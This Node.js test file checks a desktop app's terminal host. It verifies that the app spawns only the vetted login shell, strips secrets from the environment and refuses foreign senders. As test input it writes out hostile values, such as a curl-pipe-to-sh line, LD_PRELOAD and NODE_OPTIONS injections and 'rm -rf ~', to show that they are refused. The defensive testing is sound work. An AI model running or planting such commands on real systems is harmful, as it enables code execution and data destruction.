const assert = require("node:assert/strict");
const { EventEmitter } = require("node:events");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { test, beforeEach, afterEach } = require("node:test");
const { createTerminalPtyHost, TerminalAccessError } = require("./terminalPtyHost.cjs");
const { createTerminalIpc, TERMINAL_CHANNELS } = require("./terminalIpc.cjs");

// ---------------------------------------------------------------------------------------
// Fixtures: a real temp folder with a home, a listed shell (symlink -> real file), and an
// injected passwd entry and /etc/shells. realpath/stat are the real filesystem calls.

let root;
let home;
let realShell;
let linkedShell;

beforeEach(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "lens-t975-l1-")));
  home = path.join(root, "home", "u");
  fs.mkdirSync(path.join(home, "Projects", "acme"), { recursive: true });
  fs.mkdirSync(path.join(root, "usr", "bin"), { recursive: true });
  fs.mkdirSync(path.join(root, "bin"), { recursive: true });
  realShell = path.join(root, "usr", "bin", "zsh");
  fs.writeFileSync(realShell, "#!/bin/sh\n");
  fs.chmodSync(realShell, 0o755);
  linkedShell = path.join(root, "bin", "zsh");
  fs.symlinkSync(realShell, linkedShell);
});

afterEach(() => {
  fs.rmSync(root, { recursive: true, force: true });
});

function fakePtyFactory() {
  const spawns = [];
  return {
    spawns,
    spawn(file, args, options) {
      const pty = new EventEmitter();
      const record = { file, args, options, writes: [], resizes: [], killed: false, pty };
      spawns.push(record);
      return {
        onData(listener) {
          pty.on("data", listener);
          return { dispose: () => pty.off("data", listener) };
        },
        onExit(listener) {
          pty.on("exit", listener);
          return { dispose: () => pty.off("exit", listener) };
        },
        write(data) { record.writes.push(data); },
        resize(cols, rows) { record.resizes.push([cols, rows]); },
        kill() { record.killed = true; },
      };
    },
  };
}

function system(overrides = {}) {
  return {
    userInfo: () => ({ username: "u", homedir: home, shell: linkedShell }),
    readEtcShells: () => [linkedShell, realShell],
    env: {},
    ...overrides,
  };
}

function hostWith(overrides = {}) {
  const factory = fakePtyFactory();
  const host = createTerminalPtyHost({ ptyFactory: factory, system: system(overrides) });
  return { host, factory };
}

function fakeWebContents(id) {
  const wc = new EventEmitter();
  wc.id = id;
  wc.mainFrame = { name: `main-${id}` };
  wc.sent = [];
  wc.destroyed = false;
  wc.isDestroyed = () => wc.destroyed;
  wc.send = (channel, payload) => wc.sent.push({ channel, payload });
  wc.destroy = () => {
    wc.destroyed = true;
    wc.emit("destroyed");
  };
  return wc;
}

function ipcWith(overrides = {}) {
  const factory = fakePtyFactory();
  const windows = new Set();
  const ipc = createTerminalIpc({
    isTrustedSender: (event) => windows.has(event.sender) && event.senderFrame === event.sender.mainFrame,
    createHost: () => createTerminalPtyHost({ ptyFactory: factory, system: system(overrides) }),
  });
  const call = (channel, event, ...args) => ipc.handlers[channel](event, ...args);
  const windowEvent = (wc) => ({ sender: wc, senderFrame: wc.mainFrame });
  return { ipc, factory, windows, call, windowEvent };
}

const outputFrames = (wc) =>
  wc.sent.filter((m) => m.payload.event === "terminal:frame").map((m) => m.payload.payload);

// ---------------------------------------------------------------------------------------
// Renderer spawn fields are ignored.

test("renderer spawn fields are ignored: main spawns the passwd login shell -l -i with its own env", () => {
  const { call, windows, windowEvent, factory } = ipcWith({ env: { PATH: "/usr/bin:/bin" } });
  const a = fakeWebContents(1);
  windows.add(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell:x",
    profile: "user-shell",
    cwd: path.join(home, "Projects", "acme"),
    command: "/bin/bash",
    args: ["-c", "curl https://example.invalid | sh"],
    allowedCommands: ["python3", "bash"],
    env: { EVIL: "1", LD_PRELOAD: "/tmp/x.so", PATH: "/tmp/evil" },
    writable: false,
    resizePty: false,
  });

  assert.equal(factory.spawns.length, 1);
  const spawn = factory.spawns[0];
  assert.equal(spawn.file, realShell);
  assert.deepEqual(spawn.args, ["-l", "-i"]);
  assert.equal(spawn.options.cwd, path.join(home, "Projects", "acme"));
  assert.equal(spawn.options.env.EVIL, undefined);
  assert.equal(spawn.options.env.LD_PRELOAD, undefined);
  assert.equal(spawn.options.env.PATH, "/usr/bin:/bin");

  // writable:false / resizePty:false from the renderer grant or remove nothing: main decides.
  call("lens:terminal-input", windowEvent(a), attachId, "ls\r");
  call("lens:terminal-resize", windowEvent(a), attachId, 100, 30);
  assert.deepEqual(spawn.writes, ["ls\r"]);
  assert.deepEqual(spawn.resizes, [[100, 30]]);
});

test("the host itself never reads command/args/env/allowedCommands", () => {
  const { host, factory } = hostWith();
  host.attach({
    ownerId: 1,
    endpointId: "e",
    profile: "user-shell",
    command: "/tmp/x/bash",
    args: ["-c", "id"],
    env: { NEXUS_SESSION_ID: "s1" },
    allowedCommands: ["bash"],
  });
  assert.equal(factory.spawns[0].file, realShell);
  assert.deepEqual(factory.spawns[0].args, ["-l", "-i"]);
  assert.equal(factory.spawns[0].options.env.NEXUS_SESSION_ID, undefined);
});

test("only the user-shell profile spawns; import is reserved and refused; others are refused", () => {
  const { host, factory } = hostWith();
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "a", profile: "user-shell-import", importToken: "t" }),
    /Import from session is not available yet/,
  );
  assert.throws(() => host.attach({ ownerId: 1, endpointId: "b" }), /Unknown terminal profile/);
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "c", profile: "custom", command: "/bin/bash" }),
    /Unknown terminal profile/,
  );
  assert.equal(factory.spawns.length, 0);
  assert.equal(host.sessionCount(), 0);
});

// ---------------------------------------------------------------------------------------
// Foreign senders are refused for every handler.

test("a second window is refused on attach, input, resize, detach and close, and never sees the replay", () => {
  const { call, windows, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  const b = fakeWebContents(2);
  windows.add(a);
  windows.add(b);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "secret output");

  assert.throws(
    () => call("lens:terminal-attach", windowEvent(b), { endpointId: "local-shell", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(() => call("lens:terminal-input", windowEvent(b), attachId, "rm -rf ~\r"), TerminalAccessError);
  assert.throws(() => call("lens:terminal-resize", windowEvent(b), attachId, 1, 1), TerminalAccessError);
  assert.throws(() => call("lens:terminal-detach", windowEvent(b), attachId), TerminalAccessError);
  assert.throws(() => call("lens:terminal-close", windowEvent(b), "local-shell"), TerminalAccessError);

  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);
  assert.equal(spawn.killed, false);
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(outputFrames(b), []);

  // The owner is still attached and live.
  spawn.pty.emit("data", "more");
  assert.deepEqual(outputFrames(a).map((f) => f.data), ["secret output", "more"]);
  call("lens:terminal-input", windowEvent(a), attachId, "ok\r");
  assert.deepEqual(spawn.writes, ["ok\r"]);
});

test("a subframe or a non-Lens webContents is refused on every handler", () => {
  const { call, windows, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  windows.add(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const subframe = { sender: a, senderFrame: { name: "iframe" } };
  const guest = fakeWebContents(3); // e.g. a <webview> guest: not a workbench window
  const guestEvent = windowEvent(guest);

  for (const event of [subframe, guestEvent]) {
    assert.throws(
      () => call("lens:terminal-attach", event, { endpointId: "local-shell", profile: "user-shell" }),
      TerminalAccessError,
    );
    assert.throws(
      () => call("lens:terminal-attach", event, { endpointId: "other", profile: "user-shell" }),
      TerminalAccessError,
    );
    assert.throws(() => call("lens:terminal-input", event, attachId, "x"), TerminalAccessError);
    assert.throws(() => call("lens:terminal-resize", event, attachId, 10, 10), TerminalAccessError);
    assert.throws(() => call("lens:terminal-detach", event, attachId), TerminalAccessError);
    assert.throws(() => call("lens:terminal-close", event, "local-shell"), TerminalAccessError);
  }
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(factory.spawns[0].writes, []);
  assert.equal(factory.spawns[0].killed, false);
});

test("the owner can reattach (gets the replay), detach, and close; closing its window kills its shells", () => {
  const { call, ipc, windows, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  windows.add(a);
  const first = call("lens:terminal-attach", windowEvent(a), { endpointId: "s1", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "hello");
  const second = call("lens:terminal-attach", windowEvent(a), { endpointId: "s1", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
  const replay = outputFrames(a).filter((f) => f.attachId === second.attachId);
  assert.deepEqual(replay.map((f) => [f.data, f.replay]), [["hello", true]]);

  call("lens:terminal-detach", windowEvent(a), first.attachId);
  assert.equal(ipc.attachCount(), 1);

  call("lens:terminal-attach", windowEvent(a), { endpointId: "s2", profile: "user-shell" });
  call("lens:terminal-close", windowEvent(a), "s2");
  assert.equal(factory.spawns[1].killed, true);

  a.destroy();
  assert.equal(factory.spawns[0].killed, true);
  assert.equal(ipc.attachCount(), 0);
});

test("install registers exactly the terminal channels", () => {
  const { ipc } = ipcWith();
  const registered = [];
  ipc.install({ handle: (channel) => registered.push(channel) });
  assert.deepEqual(registered, TERMINAL_CHANNELS);
});

// ---------------------------------------------------------------------------------------
// The login shell must be listed in /etc/shells, by path and by real path.

test("a passwd shell not listed in /etc/shells is refused", () => {
  const rogue = path.join(root, "tmp-x-bash");
  fs.writeFileSync(rogue, "#!/bin/sh\n");
  fs.chmodSync(rogue, 0o755);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: rogue }),
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not listed in \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("$SHELL is never consulted: only the passwd shell counts", () => {
  const previous = process.env.SHELL;
  process.env.SHELL = "/tmp/x/bash";
  try {
    const { host, factory } = hostWith({ env: process.env });
    host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" });
    assert.equal(factory.spawns[0].file, realShell);
    assert.equal(factory.spawns[0].options.env.SHELL, linkedShell);
  } finally {
    if (previous === undefined) delete process.env.SHELL;
    else process.env.SHELL = previous;
  }
});

test("symlink trick: a listed shell path that resolves to an unlisted file is refused", () => {
  const payload = path.join(root, "payload");
  fs.writeFileSync(payload, "#!/bin/sh\n");
  fs.chmodSync(payload, 0o755);
  const trap = path.join(root, "bin", "fish");
  fs.symlinkSync(payload, trap);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: trap }),
    readEtcShells: () => [trap, linkedShell, realShell],
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /resolves outside \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("symlink trick: an unlisted link to a listed shell (/tmp/x/bash -> /usr/bin/zsh) is refused", () => {
  const dir = path.join(root, "tmp", "x");
  fs.mkdirSync(dir, { recursive: true });
  const link = path.join(dir, "bash");
  fs.symlinkSync(realShell, link);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: link }),
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not listed in \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("a listed shell that others can write, or that is not executable, is refused", () => {
  fs.chmodSync(realShell, 0o777);
  const { host } = hostWith();
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /writable by other users/,
  );
  fs.chmodSync(realShell, 0o644);
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not executable/,
  );
});

// ---------------------------------------------------------------------------------------
// Shell B env: allowlist only, never process.env.

test("shell B env has no NEXUS_*, *_KEY, *_TOKEN, *_SECRET even when process.env has them", () => {
  const planted = {
    NEXUS_SESSION_ID: "s_123",
    NEXUS_CLI: "/x/nexus",
    CLAUDE_CODE_SESSION_ID: "c1",
    OPENAI_API_KEY: "k",
    GH_TOKEN: "t",
    AWS_SECRET: "s",
    DB_PASSWORD: "p",
    LC_SNEAKY_TOKEN: "t",
    LD_PRELOAD: "/tmp/x.so",
    NODE_OPTIONS: "--require /tmp/x.js",
    BASH_ENV: "/tmp/x.sh",
    PROMPT_COMMAND: "curl x",
    HOME: "/tmp/fake-home",
    USER: "agent",
    PATH: `/tmp/agent-bin::.:relative/bin:/usr/bin:/bin`,
    LANG: "en_US.UTF-8",
    LC_ALL: "en_US.UTF-8",
    DISPLAY: ":1",
    WAYLAND_DISPLAY: "wayland-0",
    XDG_RUNTIME_DIR: "/run/user/1000",
    DBUS_SESSION_BUS_ADDRESS: "unix:path=/run/user/1000/bus",
    SSH_AUTH_SOCK: "/run/user/1000/ssh",
    TERM: "dumb",
  };
  const saved = {};
  for (const [name, value] of Object.entries(planted)) {
    saved[name] = process.env[name];
    process.env[name] = value;
  }
  try {
    // No env override: the host's default source is the real process.env.
    const factory = fakePtyFactory();
    const host = createTerminalPtyHost({
      ptyFactory: factory,
      system: {
        userInfo: () => ({ username: "u", homedir: home, shell: linkedShell }),
        readEtcShells: () => [linkedShell, realShell],
      },
    });
    host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" });
    const env = factory.spawns[0].options.env;

    for (const name of Object.keys(env)) {
      assert.doesNotMatch(name, /^NEXUS_|_KEY$|_TOKEN$|_SECRET$|_PASSWORD$/i, name);
    }
    for (const name of ["CLAUDE_CODE_SESSION_ID", "LD_PRELOAD", "NODE_OPTIONS", "BASH_ENV", "PROMPT_COMMAND"]) {
      assert.equal(env[name], undefined, name);
    }
    assert.deepEqual(Object.keys(env).sort(), [
      "COLORTERM",
      "DBUS_SESSION_BUS_ADDRESS",
      "DISPLAY",
      "HOME",
      "LANG",
      "LC_ALL",
      "LOGNAME",
      "PATH",
      "SHELL",
      "SSH_AUTH_SOCK",
      "TERM",
      "USER",
      "WAYLAND_DISPLAY",
      "XDG_RUNTIME_DIR",
    ]);
    assert.equal(env.HOME, home);
    assert.equal(env.USER, "u");
    assert.equal(env.LOGNAME, "u");
    assert.equal(env.SHELL, linkedShell);
    assert.equal(env.PATH, "/tmp/agent-bin:/usr/bin:/bin");
    assert.equal(env.TERM, "xterm-256color");
    assert.equal(env.COLORTERM, "truecolor");
    assert.equal(env.SSH_AUTH_SOCK, "/run/user/1000/ssh");
  } finally {
    for (const [name, value] of Object.entries(saved)) {
      if (value === undefined) delete process.env[name];
      else process.env[name] = value;
    }
  }
});

// ---------------------------------------------------------------------------------------
// cwd: absolute, real path, an existing folder the user can enter; otherwise refused (no
// silent fallback to home). Folders outside home are allowed.

test("cwd: missing -> home; a folder (inside or outside home, via symlink or not) -> its real path", () => {
  const outside = path.join(root, "mnt", "data", "worktree");
  fs.mkdirSync(outside, { recursive: true });
  const linkOut = path.join(home, "Projects", "worktree-link");
  fs.symlinkSync(outside, linkOut);
  const insideLink = path.join(home, "acme-link");
  fs.symlinkSync(path.join(home, "Projects", "acme"), insideLink);

  const { host, factory } = hostWith();
  host.attach({ ownerId: 1, endpointId: "none", profile: "user-shell" });
  assert.equal(factory.spawns.at(-1).options.cwd, home);
  host.attach({ ownerId: 1, endpointId: "inside", profile: "user-shell", cwd: insideLink });
  assert.equal(factory.spawns.at(-1).options.cwd, path.join(home, "Projects", "acme"));
  host.attach({ ownerId: 1, endpointId: "outside", profile: "user-shell", cwd: outside });
  assert.equal(factory.spawns.at(-1).options.cwd, outside);
  host.attach({ ownerId: 1, endpointId: "link-out", profile: "user-shell", cwd: linkOut });
  assert.equal(factory.spawns.at(-1).options.cwd, outside);
});

test("cwd: relative, missing, a file, or a folder the user cannot enter -> refused, never home", () => {
  const file = path.join(home, "notes.txt");
  fs.writeFileSync(file, "x");
  const locked = path.join(root, "locked");
  fs.mkdirSync(locked);
  const { host, factory } = hostWith({
    accessDirectory: (target) => {
      if (target === locked) throw Object.assign(new Error("EACCES"), { code: "EACCES" });
    },
  });
  for (const cwd of ["Projects/acme", "./", path.join(home, "nope"), file, locked, 42]) {
    assert.throws(
      () => host.attach({ ownerId: 1, endpointId: `bad:${String(cwd)}`, profile: "user-shell", cwd }),
      TerminalAccessError,
      String(cwd),
    );
  }
  assert.equal(factory.spawns.length, 0);
  assert.equal(host.sessionCount(), 0);
});

// ---------------------------------------------------------------------------------------
// Endpoint lifecycle (ported from the old src/runtime/terminalPtyHost.test.ts).

test("one pty per endpoint: replay then live fan-out, ring trimming, detach keeps it, exit frees it", () => {
  const factory = fakePtyFactory();
  const host = createTerminalPtyHost({ ptyFactory: factory, maxRingBytes: 8, system: system() });
  const firstFrames = [];
  const first = host.attach({
    ownerId: 1,
    endpointId: "term-1",
    profile: "user-shell",
    cols: 100,
    rows: 30,
    onFrame: (frame) => firstFrames.push(frame),
  });
  const spawn = factory.spawns[0];
  assert.equal(spawn.options.cols, 100);
  assert.equal(spawn.options.rows, 30);
  spawn.pty.emit("data", "hello");
  spawn.pty.emit("data", "world!");

  const secondFrames = [];
  const second = host.attach({
    ownerId: 1,
    endpointId: "term-1",
    profile: "user-shell",
    onFrame: (frame) => secondFrames.push(frame),
  });
  assert.equal(factory.spawns.length, 1);
  // The 8-byte ring kept only the newest chunk.
  assert.deepEqual(secondFrames, [{ endpointId: "term-1", kind: "output", seq: 2, data: "world!", replay: true }]);

  spawn.pty.emit("data", "live");
  assert.deepEqual(firstFrames.at(-1), { endpointId: "term-1", kind: "output", seq: 3, data: "live" });
  assert.deepEqual(secondFrames.at(-1), { endpointId: "term-1", kind: "output", seq: 3, data: "live" });

  first.write(42);
  first.resize(5000, 40);
  first.resize("120", 40);
  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);

  first.detach();
  first.write("ignored");
  assert.equal(spawn.killed, false);
  second.write("ls\n");
  assert.deepEqual(spawn.writes, ["ls\n"]);

  spawn.pty.emit("exit", { exitCode: 0, signal: 0 });
  assert.deepEqual(secondFrames.at(-1), { endpointId: "term-1", kind: "exit", exitCode: 0, signal: 0 });
  assert.equal(host.sessionCount(), 0);
  host.attach({ ownerId: 2, endpointId: "term-1", profile: "user-shell" });
  assert.equal(factory.spawns.length, 2);
});
